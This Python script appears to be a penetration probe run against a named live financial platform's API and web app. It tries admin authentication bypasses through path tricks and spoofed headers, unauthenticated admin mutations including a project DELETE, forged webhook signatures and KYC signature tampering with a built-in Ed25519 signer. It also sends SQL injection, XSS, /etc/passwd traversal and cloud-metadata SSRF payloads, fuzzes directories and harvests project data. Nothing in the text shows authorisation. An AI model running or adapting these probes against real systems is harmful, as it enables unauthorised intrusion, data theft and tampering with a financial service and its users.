#!/usr/bin/env python3
import os, re, json, time, hashlib, urllib.request, urllib.error, urllib.parse
OUT='/tmp/out4'; FILES=OUT+'/files'; os.makedirs(FILES, exist_ok=True)
LOG=open(OUT+'/out.txt','w')
def P(*a):
    s=' '.join(str(x) for x in a); print(s); LOG.write(s+'\n'); LOG.flush()
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36'
def fetch(method, url, headers=None, data=None, timeout=20):
    h={'User-Agent':UA,'Accept':'*/*'}
    if headers: h.update(headers)
    req=urllib.request.Request(url, method=method, headers=h, data=data)
    try:
        r=urllib.request.urlopen(req, timeout=timeout); body=r.read(); code=r.status; hd=r.headers
    except urllib.error.HTTPError as e:
        body=e.read(); code=e.code; hd=e.headers
    except Exception as e:
        return None, {}, b'', 'ERR '+repr(e)[:200]
    hs={}
    for k,v in hd.items(): hs.setdefault(k.lower(),[]).append(v)
    return code, hs, body, 'ok'
def show(name, code, hs, body, note):
    P('---- %s -> code=%s size=%d %s' % (name, code, len(body), note))
    for k in ('access-control-allow-origin','access-control-allow-credentials','x-ratelimit-remaining','set-cookie'):
        if k in hs: P('   %s: %s' % (k, ' | '.join(hs[k])[:200]))
    if body: P('   body: '+body[:500].decode('utf-8','replace').replace('\n','\\n'))
def save(name, body):
    try: open(os.path.join(FILES,name),'wb').write(body[:200000])
    except Exception: pass
def go(name, method, url, headers=None, data=None):
    code,hs,body,note=fetch(method,url,headers,data)
    show(name,code,hs,body,note); save(name+'.body',body); return code,hs,body
API='https://api.infrastructure.finance'
APP='https://app.infrastructure.finance'
W='4rXteUmbxiXvgLqP14eQwtqkLyVNXVCBHnXyLQ9vZkSh'
W2='9WzDXwBbmkg8ZTbNMqUxvQRAyrZzDsGYdLVL9zYtAWWM'
P('### DAWN PROBE4 START', time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()))
P('### A. unauth admin GET sweep')
paths=['/admin/admins','/admin/arb/decisions','/admin/arb/events','/admin/arb/params','/admin/arb/params/history','/admin/arb/pnl','/admin/arb/routes','/admin/arb/series','/admin/arb/snapshot','/admin/arb/status','/admin/ccip/operator/orders','/admin/ccip/operator/orders/abc','/admin/ccip/operator/status','/admin/me','/admin/monitor/alerts','/admin/monitor/apy','/admin/monitor/m0/orders','/admin/monitor/vault/moves','/building/00000000-0000-0000-0000-000000000000','/change-request','/infra/changes','/infra/labels','/kyc/wallets','/kyc/wallets/'+W,'/points/blacklist','/points/epoch-snapshots','/points/export','/project/all','/project/d9e9725c-fb56-4852-b476-71ec5d4e2cc7/loans','/project/d9e9725c-fb56-4852-b476-71ec5d4e2cc7/building/full','/usdinfra/claim-preview','/usdinfra/claims','/usdinfra/swap/orders','/usdinfra/target-apy','/usdinfra/top-ups','/usdinfra/yield','/vault/holders','/vault/holders/'+W,'/vault/user-stats','/vault/wallet_subscriptions','/admin/admins/1','/admin/arb/mode']
for p in paths:
    code,hs,body,note=fetch('GET',API+p)
    P('A %-55s -> %s %s' % (p, code, body[:80].decode('utf-8','replace').replace('\n',' ')))
P('### A2 auth path-normalization variants')
for name,p in [('slash','/admin/me/'),('upper','/ADMIN/me'),('dslash','//admin/me'),('dot','/admin/./me'),('pct','/admin/%6de'),('semis','/admin/me;x=1'),('trail','/admin/admins/'),('pctslash','/admin%2fme')]:
    code,hs,body,note=fetch('GET',API+p)
    P('A2 %-10s %-22s -> %s %s' % (name, p, code, body[:80].decode('utf-8','replace')))
P('### B. unauth admin mutations')
for name,m,p,body in [('post_admin','POST','/admin/admins',b'{"email":"x@example.com"}'),('put_proj','PUT','/project/d9e9725c-fb56-4852-b476-71ec5d4e2cc7',b'{}'),('post_val','POST','/project/d9e9725c-fb56-4852-b476-71ec5d4e2cc7/valuation/post',b'{}'),('post_borrow','POST','/project/d9e9725c-fb56-4852-b476-71ec5d4e2cc7/loan/borrow-proposal',b'{}'),('post_deal','POST','/project/d9e9725c-fb56-4852-b476-71ec5d4e2cc7/deal/submit',b'{}'),('del_proj','DELETE','/project/d9e9725c-fb56-4852-b476-71ec5d4e2cc7',None)]:
    code,hs,b,note=fetch(m,'POST',API+p) if False else fetch(m,'POST',API+p) if False else (None,None,None,None)
    code,hs,b,note=fetch(m,API+p,{'Content-Type':'application/json'},body)
    P('B %-12s %-70s -> %s %s' % (name, m+' '+p, code, b[:100].decode('utf-8','replace')))
P('### C. webhook signature checks')
for name,h,body in [('slack_nohdr',{},b'{}'),('slack_badsig',{'x-slack-signature':'v0=deadbeef','x-slack-request-timestamp':str(int(time.time()))},b'payload=%7B%7D'),('slack_emptysig',{'x-slack-signature':'','x-slack-request-timestamp':str(int(time.time()))},b'payload=%7B%7D'),('slack_nosig_ts',{'x-slack-request-timestamp':str(int(time.time()))},b'payload=%7B%7D')]:
    code,hs,b,note=fetch('POST',API+'/slack/interactive',dict({'Content-Type':'application/x-www-form-urlencoded'},**h),body)
    P('C %-16s -> %s %s' % (name, code, b[:150].decode('utf-8','replace')))
for name,h,body in [('sumsub_nohdr',{},b'{}'),('sumsub_baddigest',{'x-payload-digest':'deadbeef'},b'{}'),('sumsub_empty',{'x-payload-digest':''},b'{}')]:
    code,hs,b,note=fetch('POST',API+'/kyc/webhook',dict({'Content-Type':'application/json'},**h),body)
    P('C %-16s -> %s %s' % (name, code, b[:150].decode('utf-8','replace')))
P('### D. /admin/refresh')
for name,cookie in [('refresh_none',None),('refresh_bad','infrafi_refresh_token=abc.def.ghi')]:
    h={'Content-Type':'application/json'}
    if cookie: h['Cookie']=cookie
    code,hs,b,note=fetch('POST',API+'/admin/refresh',h,b'{}')
    P('D %-14s -> %s %s' % (name, code, b[:150].decode('utf-8','replace')))

# ---- Ed25519 pure python ----
Q = 2**255 - 19; L = 2**252 + 27742317777372353535851937790883648493
def _H(m): return hashlib.sha512(m).digest()
def _inv(x): return pow(x, Q-2, Q)
D = -121665 * _inv(121666) % Q; I = pow(2, (Q-1)//4, Q)
def _xrecover(y):
    xx = (y*y-1) * _inv(D*y*y+1)
    x = pow(xx, (Q+3)//8, Q)
    if (x*x - xx) % Q != 0: x = (x*I) % Q
    if x % 2 != 0: x = Q-x
    return x
BY = 4 * _inv(5) % Q; BX = _xrecover(BY); Bpt = [BX % Q, BY % Q]
def _ed(P,Qp):
    x1,y1=P; x2,y2=Qp
    t = (x1*x2*y1*y2) % Q
    x3=(x1*y2+x2*y1)*_inv(1+D*t); y3=(y1*y2+x1*x2)*_inv(1-D*t)
    return [x3 % Q, y3 % Q]
def _sm(P,e):
    R=[0,1]
    while e:
        if e&1: R=_ed(R,P)
        P=_ed(P,P); e>>=1
    return R
def _enc(P):
    x,y=P; b=bytearray((y | (0<<255)).to_bytes(32,'little')); b[31] |= (x&1)<<7; return bytes(b)
def _pub(seed):
    a=int.from_bytes(_H(seed)[:32],'little'); a &= (1<<254)-8; a |= (1<<254)
    return _enc(_sm(Bpt,a))
def _sign(seed,msg):
    h=_H(seed); a=int.from_bytes(h[:32],'little'); a &= (1<<254)-8; a |= (1<<254)
    r=int.from_bytes(_H(h[32:]+msg),'little') % L
    R=_enc(_sm(Bpt,r)); A=_pub(seed)
    k=int.from_bytes(_H(R+A+msg),'little') % L
    S=(r+k*a) % L
    return R + S.to_bytes(32,'little')
B58='123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'
def b58e(b):
    n=int.from_bytes(b,'big'); s=''
    while n: n,r=divmod(n,58); s=B58[r]+s
    for x in b:
        if x==0: s='1'+s
        else: break
    return s
P('### E. KYC session signature-binding tests')
seed=os.urandom(32); pub=_pub(seed); wA=b58e(pub)
P('generated wallet A:', wA)
# baseline: challenge for A, sign, session
code,hs,b,note=fetch('POST',API+'/kyc/challenge',{'Content-Type':'application/json'},json.dumps({'wallet':wA}).encode())
P('E challenge A ->', code, b[:300].decode('utf-8','replace'))
try:
    ch=json.loads(b); nonceA=ch['nonce']; msgA=ch['message']; sigA=b58e(_sign(seed, msgA.encode()))
    # baseline
    body=json.dumps({'wallet':wA,'level':'individual','nonce':nonceA,'signature':sigA}).encode()
    code,hs,bb,note=fetch('POST',API+'/kyc/session',{'Content-Type':'application/json'},body)
    P('E baseline session(A sig A) ->', code, bb[:400].decode('utf-8','replace')); save('kyc_session_baseline.body', bb)
    # replay same request
    code,hs,bb,note=fetch('POST',API+'/kyc/session',{'Content-Type':'application/json'},body)
    P('E replay same request ->', code, bb[:300].decode('utf-8','replace'))
    # mismatched: challenge for B, sign B-challenge message with A, submit wallet=B
    code,hs,bB,note=fetch('POST',API+'/kyc/challenge',{'Content-Type':'application/json'},json.dumps({'wallet':W2}).encode())
    chB=json.loads(bB); msgB=chB['message']; nonceB=chB['nonce']
    sigA_on_B=b58e(_sign(seed, msgB.encode()))
    body=json.dumps({'wallet':W2,'level':'individual','nonce':nonceB,'signature':sigA_on_B}).encode()
    code,hs,bb,note=fetch('POST',API+'/kyc/session',{'Content-Type':'application/json'},body)
    P('E cross-wallet: B challenge signed by A, wallet=B ->', code, bb[:400].decode('utf-8','replace')); save('kyc_session_cross.body', bb)
    # mismatch wallet field: challenge for A, sign A message, submit wallet=B, nonce A
    body=json.dumps({'wallet':W2,'level':'individual','nonce':nonceA,'signature':sigA}).encode()
    code,hs,bb,note=fetch('POST',API+'/kyc/session',{'Content-Type':'application/json'},body)
    P('E wallet-field mismatch (nonce A, wallet B) ->', code, bb[:300].decode('utf-8','replace'))
    # signature by A over a different message (modified text)
    sigBad=b58e(_sign(seed, b'hello'))
    body=json.dumps({'wallet':wA,'level':'individual','nonce':nonceB,'signature':sigBad}).encode()
    code,hs,bb,note=fetch('POST',API+'/kyc/session',{'Content-Type':'application/json'},body)
    P('E wrong-message sig ->', code, bb[:300].decode('utf-8','replace'))
    # level tampering
    body=json.dumps({'wallet':wA,'level':'basic','nonce':nonceB,'signature':sigA}).encode()
    code,hs,bb,note=fetch('POST',API+'/kyc/session',{'Content-Type':'application/json'},body)
    P('E level=basic ->', code, bb[:300].decode('utf-8','replace'))
except Exception as e:
    P('E ERR', repr(e)[:300])
P('### F. misc probes')
for name,m,p,h,d in [('wdq_u64','GET','/vault/withdrawals/quote?wallet='+W+'&amount=18446744073709551615',None,None),('wdq_i64','GET','/vault/withdrawals/quote?wallet='+W+'&amount=9223372036854775807',None,None),('wdq_1e20','GET','/vault/withdrawals/quote?wallet='+W+'&amount=100000000000000000000',None,None),('meta_other','GET','/project/8ee15173-b7c1-4622-9b5a-5fa3e2f7580c/metadata',None,None),('bld_other','GET','/project/8ee15173-b7c1-4622-9b5a-5fa3e2f7580c/building',None,None),('navhist_3650','GET','/vault/solana/nav/history?days=3650',None,None),('navhist_3651','GET','/vault/solana/nav/history?days=3651',None,None)]:
    code,hs,bb,note=fetch(m,API+p,h,d)
    P('F %-12s -> %s %s' % (name, code, bb[:400].decode('utf-8','replace'))); save(name+'.body', bb)

P('### G. LEAD ASK 1: admin auth-bypass path/header tricks')
for name,p in [('p_slash','/project/all/'),('p_dslash','//project/all'),('p_dot','/./project/all'),('p_dotdot','/project/../project/all'),('p_pct','/project%2fall'),('p_upper','/PROJECT/all'),('p_slash_uuid','/project/d9e9725c-fb56-4852-b476-71ec5d4e2cc7/'),('p_holders_slash','/vault/holders/')]:
    code,hs,bb,note=fetch('GET',API+p)
    P('G %-18s %-50s -> %s %s' % (name, p, code, bb[:100].decode('utf-8','replace')))
hdrsets=[
 ('xorig',{'X-Original-URL':'/project/all'}),('xrewrite',{'X-Rewrite-URL':'/project/all'}),('xff',{'X-Forwarded-For':'127.0.0.1'}),('xfhost',{'X-Forwarded-Host':'localhost'}),('xauth_empty',{'X-Auth-Token':''}),('xauth_null',{'X-Auth-Token':'null'}),('xauth_undef',{'X-Auth-Token':'undefined'}),('bearer_null',{'Authorization':'Bearer null'}),('cookie_null',{'Cookie':'accessToken=null'}),('xff_admin',{'X-Forwarded-For':'127.0.0.1','X-Real-IP':'127.0.0.1','X-Original-URL':'/admin/me'}),('all_headers',{'X-Original-URL':'/project/all','X-Rewrite-URL':'/project/all','X-Forwarded-For':'127.0.0.1','X-Forwarded-Host':'localhost','X-Auth-Token':'null','Authorization':'Bearer null','Cookie':'accessToken=null'})]
for name,h in hdrsets:
    code,hs,bb,note=fetch('GET',API+'/project/all',h)
    P('G hdr %-12s /project/all -> %s %s' % (name, code, bb[:100].decode('utf-8','replace')))
for name,p in [('app_pa','/api/project/all'),('app_apa','/api/api/project/all'),('app_infrafi_pa','/api/infrafi/project/all'),('app_infrafi_admins','/api/infrafi/admin/admins')]:
    code,hs,bb,note=fetch('GET',APP+p)
    P('G app %-18s %-30s -> %s %s %s' % (name, p, code, len(bb), bb[:80].decode('utf-8','replace').replace('\n',' ')))
for name,m,p,h in [('post_proj_trick','POST','/project/',{'Content-Type':'application/json'}),('put_via_post','POST','/admin/admins',{'Content-Type':'application/json','X-HTTP-Method-Override':'PUT'})]:
    code,hs,bb,note=fetch(m,API+p,h,None if name=='put_via_post' else b'{}')
    P('G %-18s %-30s -> %s %s' % (name, m+' '+p, code, bb[:100].decode('utf-8','replace')))
P('### H. LEAD ASK 2: kyc/withdrawal extra')
for name,p in [('kyc_path_w','/kyc/status/'+W),('wdq_trav','/vault/withdrawals/quote?wallet=../../etc/passwd&amount=1'),('wdq_url','/vault/withdrawals/quote?wallet=http://169.254.169.254/&amount=1'),('wdq_sqli2','/vault/withdrawals/quote?wallet=%27%20OR%201%3D1--&amount=1')]:
    code,hs,bb,note=fetch('GET',API+p)
    P('H %-14s %-60s -> %s %s' % (name, p[:60], code, bb[:150].decode('utf-8','replace')))
P('### I. LEAD ASK 3: public data loops')
try:
    code,hs,bb,note=fetch('GET',API+'/project')
    projs=json.loads(bb); ids=[x['id'] for x in projs if x.get('id')]
    P('I projects', len(ids))
    meta_n=0; bld_n=0; bld_sz=0
    for pid in ids:
        c,h,b2,nt=fetch('GET',API+'/project/%s/metadata'%pid)
        if c==200: meta_n+=1
        else: P('I meta non200', pid, c, b2[:120].decode('utf-8','replace'))
        c,h,b2,nt=fetch('GET',API+'/project/%s/building'%pid)
        if c==200 and b2 not in (b'[]',b'[]\n'):
            bld_n+=1; bld_sz+=len(b2); P('I building', pid, 'size', len(b2), b2[:200].decode('utf-8','replace'))
        elif c!=200: P('I building non200', pid, c, b2[:120].decode('utf-8','replace'))
    P('I metadata 200:', meta_n, ' buildings non-empty:', bld_n, 'total bytes', bld_sz)
except Exception as e:
    P('I ERR', repr(e)[:200])
for name,p in [('pts_sqli1',"/points/%27%20OR%201%3D1--"),('pts_sqli2','/points/1%20UNION%20SELECT%20null--'),('pts_slash','/points/a/b'),('pts_xss','/points/%3Cscript%3Ealert(1)%3C/script%3E'),('rank_sqli',"/points/leaderboard/rank/%27%20OR%201%3D1--")]:
    code,hs,bb,note=fetch('GET',API+p)
    P('I %-10s %-40s -> %s %s' % (name, p, code, bb[:150].decode('utf-8','replace')))
P('### J. LEAD ASK 4: OPTIONS/TRACE')
for name,m,p in [('opt_login','OPTIONS','/admin/login'),('trace_project','TRACE','/project'),('trace_admin','TRACE','/admin/me'),('opt_root','OPTIONS','/')]:
    code,hs,bb,note=fetch(m,API+p,{'Origin':'https://evil.example'})
    P('J %-14s %-6s %-14s -> %s allow=%s acao=%s' % (name,m,p,code,hs.get('allow'),hs.get('access-control-allow-origin')))
    if bb: P('   body:', bb[:200].decode('utf-8','replace').replace('\n',' '))
P('### K. Solana RPC via runner')
SOL='https://api.mainnet-beta.solana.com'
for name,addr in [('mint','dawn7ZUF7h7anFuEsDdAU1Y3HYwikwqNMAENZsQJdNL'),('vault1','EZ8sq2FNnmqQo254irAMGNp7c6B7DPuKh22SyXAwuXSn'),('vault2','4rXteUmbxiXvgLqP14eQwtqkLyVNXVCBHnXyLQ9vZkSh')]:
    body=json.dumps({'jsonrpc':'2.0','id':1,'method':'getAccountInfo','params':[addr,{'encoding':'base64','commitment':'confirmed'}]}).encode()
    code,hs,bb,note=fetch('POST',SOL,{'Content-Type':'application/json'},body)
    P('K %-8s %s -> %s %s' % (name, addr[:12], code, bb[:250].decode('utf-8','replace')))
# save full account payload for w1
try:
    outs={}
    for name,addr in [('mint','dawn7ZUF7h7anFuEsDdAU1Y3HYwikwqNMAENZsQJdNL'),('vault1','EZ8sq2FNnmqQo254irAMGNp7c6B7DPuKh22SyXAwuXSn'),('vault2','4rXteUmbxiXvgLqP14eQwtqkLyVNXVCBHnXyLQ9vZkSh')]:
        body=json.dumps({'jsonrpc':'2.0','id':1,'method':'getAccountInfo','params':[addr,{'encoding':'base64','commitment':'confirmed'}]}).encode()
        code,hs,bb,note=fetch('POST',SOL,{'Content-Type':'application/json'},body)
        outs[name]={'addr':addr,'status':code,'body':bb.decode('utf-8','replace')}
    save('solana_rpc_accounts.json', json.dumps(outs).encode())
except Exception as e:
    P('K save err', repr(e)[:150])


P('### L. directory fuzz + cache + project fields')
for path in ['/admin/health','/internal','/internal/health','/debug/pprof','/actuator/health','/api/v1/project','/v1/project','/project/export','/vault/withdrawals','/vault/holders/all','/admin/export','/admin/audit','/admin/change-requests','/change-requests','/api/admin/me','/test','/version','/info','/ready','/live','/liveness','/readiness','/graphql','/graphql/','/admin/graphql','/swagger.json','/api-docs','/docs/openapi.json']:
    code,hs,bb,note=fetch('GET',API+path)
    P('L %-24s -> %s %s' % (path, code, bb[:100].decode('utf-8','replace').replace('\n',' ')))
for path in ['/api/infrafi/health','/api/infrafi/project','/api/infrafi/openapi.json','/api/og','/api/health','/api/infrafi/project/metrics','/api/infrafi/vault/solana/nav']:
    code,hs,bb,note=fetch('GET',APP+path)
    P('L app %-34s -> %s %s' % (path, code, bb[:120].decode('utf-8','replace').replace('\n',' ')))
for name,path in [('cache_quote1','/vault/withdrawals/quote?wallet='+W+'&amount=12345'),('cache_quote2','/vault/withdrawals/quote?wallet='+W+'&amount=12345'),('cache_points','/points/'+W),('cache_nav','/vault/solana/nav')]:
    code,hs,bb,note=fetch('GET',API+path)
    P('L %-14s -> %s age=%s cf-cache=%s cc=%s' % (name, code, hs.get('age'), hs.get('cf-cache-status'), hs.get('cache-control')))
try:
    code,hs,bb,note=fetch('GET',API+'/project')
    projs=json.loads(bb)
    P('L project count', len(projs), 'keys', sorted(projs[0].keys()))
    nn=[p for p in projs if p.get('notes')]
    P('L non-null notes:', len(nn), [str(p.get('notes'))[:120] for p in nn[:5]])
    P('L statuses', sorted(set(str(p.get('status')) for p in projs)))
    P('L largest project', max(projs, key=lambda p: len(json.dumps(p)))['id'], len(json.dumps(max(projs, key=lambda p: len(json.dumps(p))))))
    P('L sample full project', json.dumps(projs[0])[:600])
except Exception as e:
    P('L proj err', repr(e)[:200])

P('### DAWN PROBE4 DONE')
LOG.close()
